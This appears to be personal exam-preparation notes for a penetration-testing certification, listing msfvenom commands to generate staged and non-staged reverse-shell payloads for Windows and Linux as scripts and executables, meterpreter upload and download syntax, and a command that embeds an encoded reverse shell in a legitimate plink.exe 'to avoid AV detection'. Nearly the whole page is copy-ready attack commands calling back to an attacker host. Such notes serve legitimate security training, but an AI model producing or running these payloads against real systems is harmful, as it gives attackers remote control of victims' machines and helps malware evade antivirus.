## Goals
* To create MSF payloads
* Allowed in exam
* **Web full shell**: https://github.com/lethanhtung01011980/Notes/wiki/Create-reverse-shell-payload

## 1. Staged vs. non-staged payloads
* Default in MSF is staged payload.
* List payload: `msfvenom -l payload`
* To filter payload: `msfvenom -l payload | grep linux | grep shell_reverse_tcp`
* To list format: ` msfvenom -l format`
* sessions 1
* shell

Non-staged: Payload in one go. windows/shell_reverse_tcp
* nc -lnvp
* `msfvenom -p windows/shell_reverse_tcp LHOST=attacker_ip LPORT=5678 -f python -o shell_reverse_nonstaged.py`

Staged: Payload in two parts. windows/shell/reverse_tcp
* Use multi-handler: [here](https://github.com/lethanhtung01011980/Notes/wiki/Create-reverse-shell-listener)
* `msfvenom -p windows/shell/reverse_tcp LHOST=attacker_ip LPORT=5678 -f python -o shell_reverse_staged.py`

For Windows
* windows/x64/shell_reverse_tcp
* windows/shell_reverse_tcp

For Linux
* linux/x64/shell_reverse_tcp
* linux/x86/shell_reverse_tcp
* linux/x64/shell/reverse_tcp
* linux/x86/shell/reverse_tcp

### 1.1 Partial payload
* WIndows: `msfvenom -p windows/shell_reverse_tcp LHOST=attacker_ip LPORT=5678 -f python -o shell_reverse_nonstaged.py`
* Linux: `msfvenom -p linux/x86/shell_reverse_tcp LHOST=attacker_ip LPORT=5678 -f python -o shell_reverse_nonstaged.py`
* -f python,c...

### 1.2 Executable output
Windows
* Windows x86: **`msfvenom -p windows/shell_reverse_tcp LHOST=Attacker_IP LPORT=Attacker_Listener_Port EXITFUNC=thread -f exe -a x86 --platform windows -o win_shell_reverse_nonstaged.exe`**
* Windows x64: **`msfvenom -p windows/x64/shell_reverse_tcp LHOST=Attacker_IP LPORT=Attacker_Listener_Port EXITFUNC=thread -f exe -a x64 --platform windows -o win_shell_reverse_nonstaged.exe`**

Linux
* Linux x86: **`msfvenom -p linux/x86/shell_reverse_tcp LHOST=Attacker_IP LPORT=Attacker_Listener_Port EXITFUNC=thread -f elf -o linux_shell_reverse_nonstaged**
* Linux x64: **`msfvenom -p linux/x64/shell_reverse_tcp LHOST=Attacker_IP LPORT=Attacker_Listener_Port EXITFUNC=thread -f elf -o linux_shell_reverse_nonstaged**

## 2. Upload and download (Not allowed)
* Must use `\\`: `meterpreter > upload /usr/share/windows-binaries/nc.exe c:\\Users\\Offsec`
* Can use double quote or `\\`: `download "c:\Windows\system32\calc.exe" /tmp/calc.exe`

## 3. Inject a payload into an existing PE executable
To avoid AV detection
* `msfvenom -p windows/shell_reverse_tcp LHOST=attacker-ip LPORT=4444 -f exe -e x86/shikata_ga_nai -i 9 -x /usr/share/windows-binaries/plink.exe -o shell_reverse_msf_encoded_embedded.exe`
